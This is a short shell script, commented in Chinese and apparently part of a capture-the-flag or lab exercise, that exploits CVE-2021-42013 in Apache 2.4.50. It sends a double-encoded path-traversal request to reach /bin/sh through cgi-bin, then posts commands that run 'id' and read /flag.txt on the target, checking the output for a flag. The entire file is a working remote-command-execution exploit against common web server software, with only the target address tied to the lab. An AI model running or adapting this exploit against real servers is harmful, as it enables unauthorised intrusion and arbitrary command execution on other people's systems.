#!/bin/sh
# entry01 — CVE-2021-42013，在 dev01 内执行
set -eu

URL='http://10.92.10.10/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh'
echo "[*] entry01: Apache 2.4.50 路径穿越 + CGI 执行"
out=$(curl --path-as-is -sS "$URL" --data 'echo Content-Type: text/plain; echo; id; cat /flag.txt')
printf '%s\n' "$out"
case "$out" in
  *'FLAG{entry01'*) echo "[+] entry01 Flag 已获取"; exit 0 ;;
  *) echo "[-] entry01 未获取 Flag"; exit 1 ;;
esac
